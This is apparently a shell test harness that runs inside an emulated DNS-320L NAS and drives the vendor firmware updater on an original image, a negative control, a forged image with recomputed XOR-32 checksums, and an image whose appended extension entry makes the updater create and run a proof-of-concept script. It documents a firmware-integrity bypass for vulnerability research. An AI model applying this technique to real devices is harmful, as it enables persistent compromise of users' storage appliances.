#!/bin/sh
# Runs inside the emulated DNS-320L as root (console shell driven by run_vm.py).
# Drives the unmodified vendor updater on four images and reports through the virtio-serial
# port (clean channel, no console noise).  busybox here has no od/xxd/strings.
L=/dev/vport0p1
say() { echo "$*" > $L; }
step() { # name, command...
 name=$1; shift
 ( sleep 240; echo "WATCHDOG: killing upload_firmware" > $L; killall upload_firmware ) &
 wd=$!
 say "### $name"
 say "\$ $*"
 "$@" > /tmp/$name.log 2>&1
 say "--- exit code: $?"
 kill $wd 2>/dev/null
 tr -d '\r' < /tmp/$name.log > $L
 say ""
}
flashcalls() { # erase + nandwrite lines in full, the nanddump read-back calls summarised
 grep -v nanddump /lab/nand/flash.log > $L
 echo "(+ $(grep -c nanddump /lab/nand/flash.log) nanddump read-back calls, e.g. $(grep nanddump /lab/nand/flash.log | head -1))" > $L
}
clean() { rm -f /usr/local/upload/firmware /usr/local/upload/uImage /usr/local/upload/uRamdisk /usr/local/upload/image.cfs /usr/local/upload/default.tar.gz; }
name_of() { dd if="$1" bs=1 skip=$2 count=32 2>/dev/null | tr -cd 'A-Za-z0-9 ._+-'; }   # uImage name field (32 bytes)
say "=== BEGIN guest_cli ==="
say "# $(uname -a)"
say "# $(cat /etc/version 2>/dev/null) | $(upload_firmware -h 2>&1 | head -1)"
sh /lab/nand_on.sh > $L
say "--- vendor reboot calls suppressed by the lab (mydlink agent watchdog):"; cat /tmp/lab_reboot.log 2>/dev/null | sort | uniq -c > $L
mkdir -p /tmp/fw
cd /tmp/fw
cat /lab/fw/orig.head /lab/fw/tail.bin > orig.img
cat /lab/fw/broken.head /lab/fw/tail.bin > broken.img
cat /lab/fw/forged.head /lab/fw/tail.bin > forged.img
cat /lab/fw/ext.head /lab/fw/tail.bin /lab/fw/ext.tail > ext.img
step images_md5 md5sum orig.img broken.img forged.img ext.img
say "--- kernel uImage name field (image bytes 0xA0..0xBF) of each image:"
for f in orig.img broken.img forged.img ext.img; do say "$f : '$(name_of $f 160)'"; done     # 0xA0 = section 1 (0x80) + uImage name (0x20)
say ""
say "## A. original vendor image (baseline)"
: > /lab/nand/flash.log
step A_alloc upload_firmware -c auto
step A_cp cp /tmp/fw/orig.img /usr/local/upload/firmware
step A_run upload_firmware -D -n firmware
flashcalls
say ""
say "## B. one field edited, ORIGINAL checksum words kept (negative control)"
clean
: > /lab/nand/flash.log
step B_cp cp /tmp/fw/broken.img /usr/local/upload/firmware
step B_run upload_firmware -D -n firmware
say "--- files left in /usr/local/upload:"; ls -lA /usr/local/upload > $L
flashcalls
say ""
say "## C. forged image (payload edited, magic kept, four XOR-32 words recomputed)"
clean
: > /lab/nand/flash.log
step C_cp cp /tmp/fw/forged.img /usr/local/upload/firmware
step C_run upload_firmware -D -n firmware
flashcalls
say "--- what the stand-in NAND now holds:"
ls -l /lab/nand/mtd1 /lab/nand/mtd2 /lab/nand/mtd3 > $L
step C_mtd_md5 md5sum /lab/nand/mtd1 /lab/nand/mtd2 /lab/nand/mtd3
say "--- kernel uImage name now inside the staged NAND partition mtd1: '$(name_of /lab/nand/mtd1 32)'"
say ""
say "## D. forged image + extension entry (/tmp/poc.sh, chmod 755, execute=1) appended after section 4"
clean
: > /lab/nand/flash.log
rm -f /tmp/poc.sh /tmp/poc_proof.txt
say "--- ext.img: $(wc -c < ext.img | tr -d ' ') bytes = original image $(wc -c < orig.img | tr -d ' ') bytes + 96-byte entry + $(($(wc -c < /lab/fw/ext.tail) - 96)) byte script"
step D_cp cp /tmp/fw/ext.img /usr/local/upload/firmware
step D_run upload_firmware -D -n firmware
flashcalls
step D_ls ls -l /tmp/poc.sh
say "--- content of the script as created by the vendor updater from the image:"
cat /tmp/poc.sh > $L
say "--- proof file written by that script when the updater started it:"
cat /tmp/poc_proof.txt > $L
say "=== END guest_cli ==="
